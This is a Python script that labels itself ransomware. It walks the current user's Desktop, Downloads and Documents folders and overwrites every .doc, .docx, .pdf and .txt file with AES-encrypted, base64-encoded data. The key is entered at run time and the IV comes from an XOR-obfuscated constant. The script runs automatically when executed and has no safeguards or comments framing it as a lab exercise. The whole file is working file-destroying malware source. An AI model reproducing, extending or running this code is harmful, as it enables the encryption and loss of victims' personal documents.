"""
file.py

Description: Ransomware
Compilation path: C:/Users/AJ/Desktop
Created: 2025-12
"""
import hashlib
import os
import getpass
from hashlib import sha256
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import base64
import threading

def encrypt_data(data, user_key):
    key = hashlib.sha256(user_key.encode("utf-8")).digest()
    ENCRYPTED_IV_WORD = bytes([
    0x18, 0x0f, 0x0c, 0x18, 0x1f, 0x14])
    XOR_KEY = 0x52
    iv_word = bytes(b ^ XOR_KEY for b in ENCRYPTED_IV_WORD).decode("utf-8")
    iv = hashlib.sha256(iv_word.encode("utf-8")).digest()[:16]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(pad(data, AES.block_size))

    return encrypted

def encrypt_file(full_path, user_key):

    with open(full_path, "rb") as f:
        data = f.read()

    # print(data)

    encrypted = encrypt_data(data, user_key)
    # print(encrypted)

    with open(full_path, "wb") as f:
        f.write(base64.b64encode(encrypted))
        

def main():

    username = getpass.getuser()
    print(username)  

    user_key = getpass.getpass("Enter encryption key: ")
    
    DesktopFilePath = f"C:/Users/{username}/Desktop"
    DownloadsFilePath = f"C:/Users/{username}/Downloads"
    DocumentsFilePath = f"C:/Users/{username}/Documents"

    desktopFiles = []
    for dirpath, dirnames, filenames in os.walk(DesktopFilePath):
        for filename in filenames:
            if filename.lower().endswith((".doc", ".docx", ".pdf", ".txt")) and not filename.startswith("~$"):
                desktopFiles.append(os.path.join(dirpath, filename))

    downloadsFiles = []
    for dirpath, dirnames, filenames in os.walk(DownloadsFilePath):
        for filename in filenames:
            if filename.lower().endswith((".doc", ".docx", ".pdf", ".txt")) and not filename.startswith("~$"):
                downloadsFiles.append(os.path.join(dirpath, filename))

    documentFiles = []
    for dirpath, dirnames, filenames in os.walk(DocumentsFilePath):
        for filename in filenames:
            if filename.lower().endswith((".doc", ".docx", ".pdf", ".txt")) and not filename.startswith("~$"):
                documentFiles.append(os.path.join(dirpath, filename))

    for file in desktopFiles:
        encrypt_file(file, user_key)

    for file in downloadsFiles:
        encrypt_file(file, user_key)

    for file in documentFiles:
        encrypt_file(file, user_key)

    threading.Event().wait()

main()
